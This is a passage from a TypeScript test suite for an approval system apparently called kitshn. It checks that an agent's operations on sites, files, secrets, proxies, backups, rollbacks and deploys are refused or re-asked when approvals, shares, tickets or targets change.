    expect(f.requests()).toEqual(["consumed"]);
    // One copy: the next one asks again.
    expect((await take()).askId).not.toBe(asked.askId);
  });

  scenario("says how many files there are to who approves, and to nobody before", async (f) => {
    const { add, take } = await copied(f);
    const { askId } = await take();
    const seen = await f.view("jo", askId!);
    expect(seen!.effects).toContain("Files: 2 now, 11 B, all of them");
    expect((await f.op("bot", "ask.read", { askId })).data.effects).toEqual([]);
    // Another file changes the number, and not the request.
    await add("three", "third");
    expect((await take()).askId).toBe(askId);
    await both(f, askId);
    expect((await take()).data.uploads).toHaveLength(3);
  });

  /** The rows of the files, as going back in time or a move leaves them. */
  const inSite = <T>(cardId: string, body: (sql: SqlStorage) => T) =>
    runInDurableObject(
      (env as unknown as V3Env).SITE_DO!.getByName(cardId) as unknown as DurableObjectStub<SiteDO>,
      (_, state) => body(state.storage.sql),
    );
  scenario("knows the files of a copy also after going back in time", async (f) => {
    const { cardId, add, files, read, remove, take } = await copied(f);
    await add("gone", "early");
    const early = await inSite(cardId, (sql) => sql.exec("SELECT * FROM uploads").toArray());
    expect(await remove("gone")).toMatchObject({ ok: true });
    expect(await remove("one")).toMatchObject({ ok: true });
    await inSite(cardId, (sql) => {
      for (const row of early.filter(({ id }) => id !== "two"))
        sql.exec(
          `INSERT INTO uploads VALUES (${Object.keys(row)
            .map(() => "?")
            .join(",")})`,
          ...Object.values(row),
        );
    });
    // The same file is back, and opens. One that was not in the copy came back too, and does not.
    expect(await read("one")).toMatchObject(text("first"));
    expect(await read("gone", { copy: files["one"] })).toMatchObject(no);
    expect((await take()).askId).toBeDefined();
  });

  scenario("opens nothing while the Site is on a machine, and the same files once it is back", async (f) => {
    const { cardId, read } = await copied(f);
    const at = (placeId: string) => f.sql.exec("UPDATE cards SET place_id = ? WHERE id = ?", placeId, cardId);
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    at("box");
    const away = await read("one");
    expect(away.ok).toBe(false);
    expect(away.askId).toBeUndefined();
    at("place-edge");
    expect(await read("one")).toMatchObject(text("first"));
  });

  scenario("says what to do when the day ends in the middle of a file", async (f) => {
    const { add, take, cardId } = await copied(f);
    await add("three", "a".repeat(4 * 1024 * 1024) + "end");
    await both(f, (await take()).askId);
    const { data } = await take();
    const read = (offset: number) =>
      f.op("bot", "site.upload_read", { cardId, id: "three", offset, copy: data.files.three });
    const { next } = (await read(0)).data;
    expect(next).toBeGreaterThan(0);
    f.advance(DAY + HOUR);
    const { error, askId } = await read(next);
    expect(askId).toBeUndefined();
    expect(error?.message).toContain("Send the call without copy to ask for this one file.");
  });

  scenario("opens no file of a copy for any other kind of caller", async (f) => {
    const { cardId, files } = await copied(f);
    const input = { cardId, id: "one", copy: files["one"] };
    const before = f.requests().length;
    machineOf(f);
    for (const [kind, { who, as }] of Object.entries(CALLERS)) {
      if (kind === "token") continue;
      if (["oauth", "proxy_token"].includes(kind))
        putMember(f.sql, { kind: "leaf", id: who, verifier: kind as Verifier, externalId: who, body: {} });
      f.share(TWO, { who });
      const answer = await (as ? f.as(as, "site.upload_read", input) : f.own(who, "site.upload_read", input));
      expect(answer.ok, kind).toBe(false);
    }
    for (const more of [{ preview: true }, { plugin: { name: "x", subject: null } }]) {
      f.share(TWO, { who: "bot" });
      const as = { ...CALLERS.token.as, memberId: "bot", ...more };
      expect((await f.as(as, "site.upload_read", input)).ok, JSON.stringify(more)).toBe(false);
    }
    expect(f.requests()).toHaveLength(before);
    // The caller of the copy still reads it, so each answer above is about who asked.
    expect(await f.as(CALLERS.token.as!, "site.upload_read", input)).toMatchObject(text("first"));
  });

  scenario(
    "gives another computer neither the files of a copy nor a value that the old one got",
    async (f) => {
      const { cardId } = await copied(f);
      machineOf(f);
      f.share(TWO, { who: "studio" });
      const as = (client: string) => (op: string, input: object) =>
        f.as({ verifier: "token", externalId: client }, op, input);
      const old = as("studio.access");
      const got = async (op: string, input: object) => {
        await both(f, (await old(op, input)).askId);
        const answer = await old(op, input);
        expect(answer, op).toMatchObject({ ok: true });
        return answer.data;
      };
      const key = { cardId: "api", key: "TOKEN" };
      expect(await f.op("owner", "secrets.set", { ...key, value: "x", preview: false })).toMatchObject({
        ok: true,
      });
      await got("secrets.read", key);
      const file = { cardId, id: "one", copy: (await got("site.export", { cardId })).files.one };
      for (const [op, input] of [
        ["secrets.read", key],
        ["site.upload_read", file],
      ] as const)
        expect(await old(op, input), op).toMatchObject({ ok: true });
      machineOf(f, "new.access");
      const next = as("new.access");
      expect(await next("secrets.read", key)).toMatchObject(asks);
      expect(await next("site.upload_read", file)).toMatchObject(no);
    },
  );

  scenario("opens no file of a copy once another token is the agent", async (f) => {
    const { read } = await copied(f);
    putMember(f.sql, { kind: "leaf", id: "bot", verifier: "token", externalId: "other-client", body: {} });
    expect((await read("one")).ok).toBe(false);
  });

  scenario("looks at no Site before it knows that a share reaches it", async (f) => {
    const { cardId, files } = await copied(f);
    putRoom(f.sql, { id: "far", name: "Far", parentRoomId: null });
    putCard(f.sql, card("foreign", { roomId: "far", capabilities: { workload: { driver: "site" } } }));
    const looks = [
      vi.spyOn(SiteDO.prototype, "getUpload"),
      vi.spyOn(SiteDO.prototype, "uploadStats"),
      vi.spyOn(SiteDO.prototype, "runQuery"),
    ];
    f.unshare();
    for (const [op, more] of [
      ["site.export", {}],
      ["site.upload_read", { id: "one" }],
      ["site.upload_read", { id: "one", copy: files["one"] }],
      ["site.sql", { sql: "SELECT 1" }],
    ] as const) {
      const answers = [];
      for (const id of [cardId, "foreign"]) {
        const { error, askId } = await f.op("bot", op, { cardId: id, ...more });
        expect(askId, op).toBeUndefined();
        answers.push(JSON.stringify(error).replaceAll(id, "ID"));
      }
      expect(answers[0], op).toBe(answers[1]);
      // As every call on a Card that is not there, whoever sends it.
      const { error } = await f.op("bot", op, { cardId: "invented", ...more });
      expect(error, op).toEqual({ code: "not-found", message: "No card invented" });
    }
    for (const look of looks) expect(look).not.toHaveBeenCalled();
  });

  const breaks: Record<string, (f: Fixture, now: Awaited<ReturnType<typeof copied>>) => Promise<Answer>> = {
    "a file that came after the copy, also with an earlier time": async (_f, { add, files, read }) => {
      await add("late", "later");
      return read("late", { copy: files["one"] });
    },
    "another file under the ID of one that went": async (_f, { add, read, remove }) => {
      expect(await remove("one")).toMatchObject({ ok: true });
      await add("one", "other");
      return read("one");
    },
    "another file with the ticket of the first": (_f, { files, read }) => read("two", { copy: files["one"] }),
    "a file of another Site": async (f, { files, read }) => {
      const other = await copied(f);
      return read("one", { cardId: other.cardId, copy: files["one"] });
    },
    "a changed ticket": (_f, { files, read }) => read("one", { copy: files["one"]!.slice(0, -1) + "_" }),
    "another person": (f, { read }) => {
      f.grant("garden", "kim", { asks: "owner" });
      return read("one", {}, "kim");
    },
    "a day later": (f, { read }) => {
      f.advance(DAY + HOUR);
      return read("one");
    },
    "a share that is gone": (f, { read }) => {
      f.unshare();
      return read("one");
    },
    "a share that needs one approval by now": (f, { read }) => {
      f.unshare();
      f.grant("garden", "bot", { asks: "owner" });
      return read("one");
    },
    "an approver who lost their access": (f, { read }) => {
      f.sql.exec("DELETE FROM wires WHERE id='jo'");
      return read("one");
    },
    "a request that nobody approved yet": async (f, { files, read, take }) => {
      const { askId } = await take();
      return read("one", { copy: askId + files["one"]!.slice(files["one"]!.indexOf(".")) });
    },
  };
  for (const [what, run] of Object.entries(breaks))
    scenario(`opens no file of a copy for ${what}`, async (f) => {
      const now = await copied(f);
      const before = f.requests().length;
      const answer = await run(f, now);
      // Whoever has no share any more reads what it takes, as for any other call.
      expect(answer).toMatchObject(
        what === "a share that is gone" ? { ok: false, error: { code: "refused" } } : no,
      );
      expect(f.requests().length - before).toBeLessThanOrEqual(1);
      expect(answer.askId).toBeUndefined();
    });

  scenario("opens no file of a copy during a pause", async (f) => {
    const { read } = await copied(f);
    f.pause(true);
    expect(await read("one")).toMatchObject({ ok: false, error: { code: "paused" } });
  });

  scenario("reads one file in all its parts, and again for a day, on one request", async (f) => {
    const { add, cardId, remove } = await copied(f);
    await add("three", "third");
    const read = (offset?: number) =>
      f.op("bot", "site.upload_read", { cardId, id: "three", ...(offset === undefined ? {} : { offset }) });
    const { askId } = await read();
    const seen = await f.view("jo", askId!);
    expect(seen!.effects).toEqual(expect.arrayContaining(["Name of the file: three.txt", "Size: 5 B"]));
    await both(f, askId);
    expect(await read()).toMatchObject(text("third"));
    expect(await read(2)).toMatchObject(text("ird"));
    expect(await f.op("bot", "site.upload_read", { cardId, id: "one" })).toMatchObject(asks);
    // Another file under the same ID is another request.
    expect(await remove("three")).toMatchObject({ ok: true });
    await add("three", "other");
    const next = await read();
    expect(next).toMatchObject(asks);
    expect(next.askId).not.toBe(askId);
  });

  for (const [name, on, data] of [
    ["proxy.list_tokens", "gate", { tokens: [] }],
    ["backup.list", "app", { points: [] }],
  ] as const)
    scenario(`shows one list once: ${name}`, async (f) => {
      if (on === "gate")
        putCard(f.sql, card("gate", { roomId: "garden", capabilities: { proxy: { routes: [] } } }));
      const read = () => f.op("bot", name, { cardId: on });
      /** As a page that only looks. */
      const look = async () =>
        (
          await f.post("bot", "/op/" + name, JSON.stringify({ cardId: on }), { "x-kitshn-no-ask": "1" })
        ).json<Answer>();
      const needs = { ok: false, error: { code: "approval" } };
      expect(await look()).toMatchObject(needs);
      expect(f.requests()).toEqual([]);
      const { askId } = await read();
      expect(await look()).toMatchObject(needs);
      await both(f, askId);
      // Nor does it use up the approvals.
      expect(await look()).toMatchObject(needs);
      expect(await read()).toMatchObject({ ok: true, data });
      expect((await read()).askId).not.toBe(askId);
    });

  scenario("takes one uploaded file, lets a visitor back in, and deletes the files", async (f) => {
    const active = { uploads: { enabled: true, create: "use", read: "view" } };
    expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
    const body = "hello";
    const file = {
      cardId,
      id: "a".repeat(32),
      filename: "a.txt",
      contentType: "text/plain",
      sizeBytes: body.length,
      sha256: await sha256(body),
    };
    await once(f, "site.upload_add", file, /Name of the file: a\.txt/, { body });
    const visitorId = "visitor-" + "0".repeat(40);
    await once(f, "site.block_visitor", { cardId, visitorId }, /block a visitor/);
    await once(f, "site.unblock_visitor", { cardId, visitorId }, /let a blocked visitor back/);
    await once(f, "files.delete", { cardId, path: null }, /Deletes every file of the app/);
  });

  scenario("sets Actions and a proxy once each", async (f) => {
    const actions = {
      ping: { kind: "http", title: "Ping", level: "use", url: "https://up.example.org/", method: "GET" },
    };
    await once(f, "actions.configure", { cardId: "api", actions }, /Ping/);
    putCard(f.sql, card("weather", { roomId: "garden" }));
    const proxy = { baseUrl: "https://api.example.org" };
    await once(f, "proxy.configure", { cardId: "weather", proxy }, /api\.example\.org/);
    expect(await f.op("owner", "proxy.configure", { cardId: "weather", proxy })).toMatchObject({ ok: true });
  });

  scenario("opens a port, leaves a file for a machine, and gives and takes a proxy token", async (f) => {
    const place = { id: "box", roomId: "garden", capabilities: { place: { name: "box" } } };
    putCard(f.sql, card("box", place));
    const workload = { driver: "port", hostname: "mc.example.com" };
    putCard(f.sql, card("mc", { roomId: "garden", placeId: "box", capabilities: { workload } }));
    const ops = ["ports.set", "ports.remove"].map((name) => ({ name, mode: "call", level: "control" }));
    const plugin = { plugin: "ports", version: "3.0.0", external: false, ops };
    f.sites.plugins = [{ ...plugin, capability: { workload: ["port"] } }];
    const port = { hostname: "mc.example.com", port: 25565, protocol: "udp", srv: null, backup: null };
    await once(f, "ports.set", { cardId: "mc", ...port }, /Port: 25565 over UDP/);
    await once(f, "ports.remove", { cardId: "mc" }, /mc/);
    expect(f.sites.calls).toEqual(["ports.set", "ports.remove"]);

    const body = "hello";
    const file = { cardId: "box", filename: "a.txt", size: body.length, sha256: await sha256(body) };
    await once(f, "files.drop_offline", file, /offline file a\.txt/, { body });

    const config = { baseUrl: "https://api.example.org" };
    putCard(f.sql, card("weather", { roomId: "garden", capabilities: { proxy: config } }));
    // The token calls as the bot, so the bot must be able to call without an approval.
    const calls = { targetKind: "card", targetId: "weather", level: "use", ops: ["proxy.call"] };
    f.shareAll([{ id: "calls", ...calls, requirements: [] }]);
    const token = { cardId: "weather", name: "laptop" };
    const issued = await once(f, "proxy.issue_token", token, /The token works for: 30 days/);
    const { memberId, token: secret } = issued.data as { memberId: string; token: string };
    expect(secret).toMatch(/.{20}/);
    expect(kept(f)).not.toContain(secret);
    const revoke = { cardId: "weather", memberId };
    await once(f, "proxy.revoke_token", revoke, /Token: laptop/);
  });

  scenario("asks nobody for a setting that could not work after the approvals", async (f) => {
    putCard(f.sql, card("weather", { roomId: "garden" }));
    const command = { reboot: { title: "Reboot", level: "control", run: ["reboot"] } };
    const refused = {
      "actions.configure": [{ cardId: "app", actions: command }, "exec.run on the machine"],
      "proxy.configure": [{ cardId: "weather", proxy: { baseUrl: "https://" + settings.KITSHN_HOST } }, ""],
      "proxy.issue_token": [{ cardId: "weather", name: "laptop" }, "has no config"],
    } as const;
    for (const [name, [input, says]] of Object.entries(refused)) {
      const { error, askId } = await f.op("bot", name, input);
      expect(askId, name).toBeUndefined();
      expect(error?.message, name).toContain(says);
    }
    const proxy = { baseUrl: "https://api.example.org" };
    expect(await f.op("owner", "proxy.configure", { cardId: "weather", proxy })).toMatchObject({ ok: true });
    const issued = await f.op("bot", "proxy.issue_token", { cardId: "weather", name: "laptop" });
    expect(issued.error?.message).toContain("with no Ask or passkey");
    expect(f.requests()).toEqual([]);
  });

  scenario(
    "asks again when a part that the call works on changed, which its page does not show",
    async (f) => {
      const remove = () => f.op("bot", "files.delete", { cardId, path: "index.html" });
      const asked = await remove();
      const page = (await f.view("jo", asked.askId!))!.effects;
      await both(f, asked.askId);
      // The same files answer at an address now.
      const workload = { driver: "site", hostnames: ["shop.example.com"] };
      putCard(f.sql, card("site", { roomId: "garden", capabilities: { workload } }));
      const next = await remove();
      expect(next).toMatchObject(asks);
      expect(next.askId).not.toBe(asked.askId);
      expect((await f.view("jo", next.askId!))!.effects).toEqual(page);
      await both(f, next.askId);
      // Another version is live, whose files nobody read about, and the card itself is as before.
      f.sql.exec("INSERT OR REPLACE INTO site_heads VALUES ('site','another')");
      const last = await remove();
      expect(last).toMatchObject(asks);
      expect(last.askId).not.toBe(next.askId);
    },
  );

  scenario("asks nobody for data that the Site does not keep", async (f) => {
    const visitorId = "visitor-" + "0".repeat(40);
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: { name: "box" } } }));
    const onBox = { roomId: "garden", placeId: "box", capabilities: { workload: { driver: "site" } } };
    putCard(f.sql, card("lan", onBox));
    for (const [name, input, says] of [
      ["site.kv_set", { cardId, key: "score", value: 1 }, "does not turn on kv"],
      ["site.kv_patch", { cardId, key: "score", patch: {} }, "does not turn on kv"],
      ["site.kv_delete", { cardId, key: "score" }, "does not turn on kv"],
      ["site.rows_mutate", { cardId, collection: "x", action: "delete", id: "1" }, "no Active Site"],
      ["site.import", { cardId, snapshot: { version: 1, rows: [] } }, "no Active Site"],
      ["site.block_visitor", { cardId: "lan", visitorId }, "runs on a machine"],
      ["site.sql", { cardId, sql: "SELECT 1" }, "no Active Site"],
      ["github.link_repo", { cardId: "api", repo: "no name" }, "is not a GitHub owner/name"],
    ] as const) {
      if (name === "github.link_repo") f.share(TWO, { targetId: KITSHN_ROOM_ID });
      const { error, askId } = await f.op("bot", name, input);
      expect(askId, name).toBeUndefined();
      expect(error?.message, name).toContain(says);
    }
    expect(f.requests()).toEqual([]);
  });

  scenario("keeps no file for a machine when kitshn pauses while it arrives", async (f) => {
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: { name: "box" } } }));
    const file = { cardId: "box", filename: "a.txt", size: 5, sha256: await sha256("hello") };
    const send = () => f.op("bot", "files.drop_offline", file, "hello");
    await both(f, (await send()).askId);
    // Its place is reserved before the first byte.
    f.sql.exec(`CREATE TRIGGER pauses AFTER INSERT ON offline_drops
      BEGIN INSERT OR REPLACE INTO meta (key, value) VALUES ('${PAUSE_MODE_KEY}', 'pause'); END`);
    expect((await send()).error?.message).toContain("before it was done");
    expect(f.sql.exec("SELECT 1 FROM offline_drops").toArray()).toEqual([]);
  });

  for (const [what, goesOn] of [
    ["the share is gone", false],
    // It only takes access away.
    ["kitshn pauses", true],
  ] as const)
    scenario(`${goesOn ? "goes on" : "stops"} deleting the files when ${what} meanwhile`, async (f) => {
      const bucket = settings.BUCKET!;
      const key = "files/site/keep.html";
      await bucket.put(key, "keep");
      const send = () => f.op("bot", "files.delete", { cardId, path: null });
      await both(f, (await send()).askId);
      const list = bucket.list.bind(bucket);
      const listed = vi.spyOn(bucket, "list").mockImplementationOnce(async (options) => {
        const page = await list(options);
        if (goesOn) f.pause(true);
        else f.unshare();
        return page;
      });
      expect((await send()).ok).toBe(goesOn);
      expect(listed).toHaveBeenCalled();
      expect((await bucket.head(key)) === null).toBe(goesOn);
      await bucket.delete(key);
    });

  scenario("says that kitshn is paused instead of asking", async (f) => {
    f.pause(true);
    // It only takes access away, so with a share of its own it would run now.
    const blocked = { cardId, visitorId: "visitor-" + "0".repeat(40) };
    const { error } = await f.op("bot", "site.block_visitor", blocked);
    expect(error).toMatchObject({ code: "paused", message: expect.stringContaining("no new Asks") });
    expect(f.requests()).toEqual([]);
  });
});

const RECIPE = {
  source: { commit: "abc1234", sha256: "f".repeat(64) },
  inputs: {
    zone: "example.com",
    zones: ["example.com"],
    repo: { owner: "acme", name: "shop", slug: "shop" },
  },
  apps: { app: { env: {} } },
  cards: { app: "shop" },
};

describe("the recipe of a deploy that people approved", () => {
  const save = (f: Fixture, run: string, cards: Record<string, string> = { app: "site" }) => {
    const apps = Object.fromEntries(
      Object.keys(cards).map((key) => [
        key,
        { compose: { file: "compose.yml", hostname: `${key}.example.com` } },
      ]),
    );
    return f.run(run, FILES, { name: "deploy.recipe_save", input: { ...RECIPE, apps, cards } });
  };
  const stored = (f: Fixture) =>
    f.sql.exec("SELECT 1 FROM plugin_kv WHERE scope_key='777'").toArray().length > 0;

  byRun("keeps the version before when the same recipe is stored again", async (f) => {
    await both(f, (await f.run("1")).askId);
    expect(await f.run("1")).toMatchObject({ ok: true });
    expect(await save(f, "1")).toMatchObject({ ok: true });
    const before = recipeByRepoId(f.sql, "777")!;
    f.restart();
    expect(await save(f, "1")).toMatchObject({ ok: true });
    expect(recipeByRepoId(f.sql, "777")!.previous).toEqual(before.previous);
  });

  byRun("keeps the configuration of an app that this deploy left out", async (f) => {
    const apps = {
      app: { compose: { file: "compose.yml", hostname: "app.example.com" } },
      sibling: { compose: { file: "sibling.yml", hostname: "sibling.example.com" } },
    };
    saveRecipe(f.storage, "777", "acme/shop", {
      at: 1,
      ...RECIPE,
      apps,
      cards: { app: "site", sibling: "api" },
    });
    await both(f, (await f.run("1")).askId);
    expect(await f.run("1")).toMatchObject({ ok: true });
    const changed = { ...apps, sibling: { ...apps.sibling, branch: "next" } };
    const answer = await f.run("1", FILES, {
      name: "deploy.recipe_save",
      input: { ...RECIPE, apps: changed, cards: { app: "site" } },
    });
    const result = recipeByRepoId(f.sql, "777")!;
    expect(result.current.cards.sibling).toBe("api");
    expect(result.current.apps.sibling, JSON.stringify(answer)).toEqual(apps.sibling);
  });

  for (const people of [TWO, [approval("owner")]])
    scenario(`is stored by the same run without another question (${people.length})`, async (f) => {
      const share = (more = {}) => f.share(people, { who: "shop", ...more });
      share();
      const asked = await f.run("1");
      expect(asked).toMatchObject(asks);
      expect((await save(f, "1")).ok).toBe(false);
      if (people.length === 2) await both(f, asked.askId);
      else
        await f.op("owner", "ask.answer", {
          askId: asked.askId,
          answer: "approve",
          duration: "once",
          targetScope: "card",
          opScope: "op",
        });
      // They said yes, but nothing used it yet.
      expect((await save(f, "1")).ok).toBe(false);
      expect(await f.run("1")).toMatchObject({ ok: true });
      expect((await save(f, "2")).ok, "another run").toBe(false);
      expect((await save(f, "1", { app: "site", other: "api" })).ok, "another app").toBe(false);
      f.share(people, { who: "kim" });
      expect((await save(f, "1")).ok, "no share any more").toBe(false);
      expect(stored(f)).toBe(false);
      share();
      expect((await save(f, "1")).error).toBeUndefined();
      expect(stored(f)).toBe(true);
    });
});

describe("running apps under a share that needs two approvals", () => {
  /** An app of each kind on the machine box. */
  const running = (f: Fixture) => {
    const place = { id: "box", roomId: "garden", capabilities: { place: { name: "box" } } };
    putCard(f.sql, card("box", place));
    const on = (id: string, workload: JsonObject) =>
      putCard(f.sql, card(id, { roomId: "garden", placeId: "box", capabilities: { workload } }));
    const deploy = {
      activeRelease: "20261221100000-bbbbbbb",
      retainedReleases: ["20261221100000-bbbbbbb", "20261220100000-aaaaaaa"],
      strategy: "recreate",
      commit: null,
      at: 1,
    };
    on("shop", { driver: "compose", hostname: "shop.example.com", deploy });
    on("svc", { driver: "service", hostnames: ["svc.example.com"] });
    on("pages", { driver: "site", hostnames: ["pages.example.com"] });
    const call = (plugin: string, names: string[], workload: string[]) => ({
      plugin,
      version: "3.0.0",
      external: false,
      capability: { workload },
      ops: names.map((name) => ({ name: plugin + "." + name, mode: "call", level: "control" })),
    });
    f.sites.plugins = [
      call("compose", ["restart", "rollback", "remove"], ["compose"]),
      call("service", ["start", "stop", "remove"], ["service"]),
      call("site", ["rollback", "remove"], ["site"]),
    ];
    saveRecipe(f.storage, "42", "acme/shop", { at: 1, ...RECIPE });
  };
  const shop = { cardId: "shop" };
  const ended = (
    f: Fixture,
    kind: "backup" | "deploy",
    state: "failed" | "succeeded",
    cardId = "shop",
    at = Date.now(),
  ) =>
    putJob(f.sql, {
      id: [cardId, kind, state, at].join(),
      placeId: "box",
      cardId,
      kind,
      caller: "owner",
      state,
      progress: { runId: state },
      summary: null,
      createdAt: at,
      endedAt: at,
    });

  scenario("asks nobody for a redeploy that needs GitHub when kitshn has no GitHub App", async (f) => {
    const workload = { driver: "cf-worker", script: "api", repoId: "42" };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    f.github.configured = false;
    const send = (who: string) => f.op(who, "deploy.redeploy", { cardId: "api" });
    expect(await send("owner")).toMatchObject({ ok: true, data: { mode: "cli-required" } });
    const asked = await send("bot");
    if (asked.askId) {
      await both(f, asked.askId);
      const done = await send("bot");
      expect(asked.askId, JSON.stringify(done)).toBeUndefined();
    }
  });

  scenario(
    "rolls back after one approval to the named release, and lets the machine choose without one",
    async (f) => {
      running(f);
      f.share([approval("owner")]);
      const send = (who: string) => f.op(who, "compose.rollback", shop);
      const asked = await send("bot");
      expect(
        await f.op("owner", "ask.answer", {
          askId: asked.askId,
          answer: "approve",
          duration: "once",
          targetScope: "card",
          opScope: "op",
        }),
      ).toMatchObject({ ok: true });
      expect(await send("bot")).toMatchObject({ ok: true });
      expect(f.sites.inputs[0]).toMatchObject({ releaseTag: "20261220100000-aaaaaaa" });
      expect(await send("bot")).toMatchObject(asks);
      expect(await send("owner")).toMatchObject({ ok: true });
      expect(f.sites.inputs[1]).not.toHaveProperty("releaseTag");
    },
  );

  scenario("makes one backup when two calls come at once and a result comes twice", async (f) => {
    running(f);
    const send = () => f.op("bot", "backup.run", shop);
    await both(f, (await send()).askId);
    const attempts = await Promise.all([send(), send()]);
    const done = attempts.filter((a) => a.ok);
    expect(done).toHaveLength(1);
    const id = done[0]!.data.jobId;
    f.restart();
    f.finishBackup(id, true);
    f.finishBackup(id, false);
    expect(f.sql.exec("SELECT state FROM jobs WHERE id=?", id).one().state).toBe("succeeded");
    expect(f.sites.calls).toEqual(["backup"]);
  });

  scenario("stores the recipe of a service from source on the approval of its deploy", async (f) => {
    running(f);
    f.share([approval("owner")], { who: "shop" });
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [{ name: "service.publish", mode: "session", level: "control" }],
      },
    ];
    const send = () =>
      f.run("9", FILES, {
        name: "service.publish",
        input: {
          cardId: "svc",
          command: ["bot"],
          key: "a".repeat(43),
          files: { count: 1, digest: "a".repeat(64) },
          envNames: [],
        },
      });
    const ask = await send();
    expect(ask).toMatchObject(asks);
    expect(
      await f.op("owner", "ask.answer", {
        askId: ask.askId,
        answer: "approve",
        duration: "once",
        targetScope: "card",
        opScope: "op",
      }),
    ).toMatchObject({ ok: true });
    const started = await send();
    expect(started, "start " + JSON.stringify(started.error)).toMatchObject({ ok: true });
    f.report(started.data.jobId, { kind: "start" });
    f.report(started.data.jobId, { kind: "exit", code: 0, signal: null });
    const apps = { app: { service: { command: ["bot"] } } };
    const answer = await f.run("9", FILES, {
      name: "deploy.recipe_save",
      input: { ...RECIPE, apps, cards: { app: "svc" } },
    });
    expect(answer, "save " + JSON.stringify(answer)).toMatchObject({ ok: true });
  });

  scenario("asks again for a redeploy when its workflow would run on another branch", async (f) => {
    const workload = { driver: "cf-worker", script: "api", repoId: "42", appKey: "app" };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    const set = (branch: string) =>
      saveRecipe(f.storage, "42", "acme/shop", {
        ...RECIPE,
        at: 1,
        apps: { app: { branch } },
        cards: { app: "api" },
      });
    set("main");
    const send = () => f.op("bot", "deploy.redeploy", { cardId: "api" });
    await both(f, (await send()).askId);
    set("next");
    const again = await send();
    expect(f.github.started, JSON.stringify(again)).toEqual([]);
    expect(again).toMatchObject(asks);
  });

  scenario("rolls back once, also over a restart and a repeated call", async (f) => {
    running(f);
    const send = async (id = crypto.randomUUID()) =>
      (
        await f.post("bot", "/op/compose.rollback", JSON.stringify(shop), { "x-kitshn-request-id": id })
      ).json<Answer>();
    const id = crypto.randomUUID();
    await both(f, (await send(id)).askId);
    f.restart();
    expect(await send(id)).toMatchObject({ ok: true });
    f.restart();
    expect((await send(id)).ok).toBe(false);
    expect(await send()).toMatchObject(asks);
    expect(f.sites.calls).toEqual(["compose.rollback"]);
    expect(f.sites.inputs[0]).toMatchObject({ releaseTag: "20261220100000-aaaaaaa" });
  });

  for (const people of [TWO, [approval("owner")]])
    scenario(
      `service.remove asks again when a newer version came from source (${people.length})`,
      async (f) => {
        running(f);
        f.share(people);
        const publish = (at: number) =>
          putJob(f.sql, {
            id: "publish-" + at,
            cardId: "svc",
            placeId: "box",
            kind: "session",
            caller: "owner",
            state: "succeeded",
            summary: "service.publish",
            progress: {},
            createdAt: at,
            endedAt: at,
          });
        publish(10000);
        const remove = () => f.op("bot", "service.remove", { cardId: "svc" });
        const { askId } = await remove();
        if (people.length === 2) await both(f, askId);
        else
          expect(
            await f.op("owner", "ask.answer", {
              askId,
              answer: "approve",
              duration: "once",
              targetScope: "card",
              opScope: "op",
            }),
          ).toMatchObject({ ok: true });
        publish(20000);
        const again = await remove();
        expect(f.sites.calls, JSON.stringify(again)).toEqual([]);
        expect(again).toMatchObject(asks);
      },
    );

  scenario("names the release of a Site that is active, and asks again for another one", async (f) => {
    running(f);
    const release = (revision: string, activated: string | null, current: 0 | 1) =>
      f.sql.exec(
        `INSERT INTO site_releases (revision,card_id,caller,request_id,manifest,state,current,plan,activated)
         VALUES (?,'pages','owner',?,'m',?,?,'{"placeId":"box"}',?)`,
        revision,
        revision,
        activated ? "confirmed" : "staging",
        current,
        activated,
      );
    release("20261224100000123-aaaaaaa", "{}", 1);
    const remove = () => f.op("bot", "site.remove", { cardId: "pages" });
    const asked = await remove();
    const names = "Removes the version from 24 Dec 2026, 10:00:00 UTC.";
    expect((await f.view("jo", asked.askId!))!.effects).toContain(names);
    // Files that only arrived change nothing.
    release("20261224110000123-bbbbbbb", null, 0);
    expect((await remove()).askId).toBe(asked.askId);
    await both(f, asked.askId);
    f.sql.exec("UPDATE site_releases SET current=0 WHERE card_id='pages'");
    release("20261224120000123-ccccccc", "{}", 1);
    const next = await remove();
    expect(next).toMatchObject(asks);
    expect(next.askId).not.toBe(asked.askId);
    expect(f.sites.calls).toEqual([]);
  });

  scenario("does not name a version of a Site that never went live", async (f) => {
    running(f);
    const at = Date.UTC(2026, 11, 24, 10);
    putJob(f.sql, {
      id: "staged",
      cardId: "pages",
      placeId: "box",
      kind: "deploy",
      caller: "owner",
      state: "succeeded",
      summary: "site.deploy_bundle",
      progress: {},
      createdAt: at,
      endedAt: at,
    });
    const ask = await f.op("bot", "site.remove", { cardId: "pages" });
    expect((await f.view("jo", ask.askId!))!.effects).not.toContain(
      "Removes the version from 24 Dec 2026, 10:00:00 UTC.",
    );
  });

  scenario("asks again for a teardown when the Card runs another script", async (f) => {
    const remove = () => f.op("bot", "cf-app.teardown", { cardId: "api" });
    await both(f, (await remove()).askId);
    f.workers.live("other");
    const workload = { driver: "cf-worker", script: "other", hostnames: [] };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    const again = await remove();
    expect(f.workers.calls, JSON.stringify(again)).toEqual([]);
    expect(again).toMatchObject(asks);
  });

  scenario("asks again for a restore when the app runs on another machine", async (f) => {
    running(f);
    ended(f, "backup", "succeeded");
    const send = () => f.op("bot", "backup.restore", { ...shop, runId: "succeeded", paths: ["data"] });
    await both(f, (await send()).askId);
    putCard(f.sql, card("second", { roomId: "garden", capabilities: { place: { name: "second" } } }));
    const workload = { driver: "compose", hostname: "shop.example.com" };
    putCard(f.sql, card("shop", { roomId: "garden", placeId: "second", capabilities: { workload } }));
    const again = await send();
    expect(f.sites.calls, JSON.stringify(again)).toEqual([]);
    expect(again).toMatchObject(asks);
  });

  scenario("restores once, also when the machine was away and kitshn started again", async (f) => {
    running(f);
    ended(f, "backup", "succeeded");
    const input = { ...shop, runId: "succeeded", paths: ["data"] };
    const send = async (id = crypto.randomUUID()) =>
      (
        await f.post("bot", "/op/backup.restore", JSON.stringify(input), { "x-kitshn-request-id": id })
      ).json<Answer>();
    await both(f, (await send()).askId);
    f.restart();
    f.sites.offline = true;
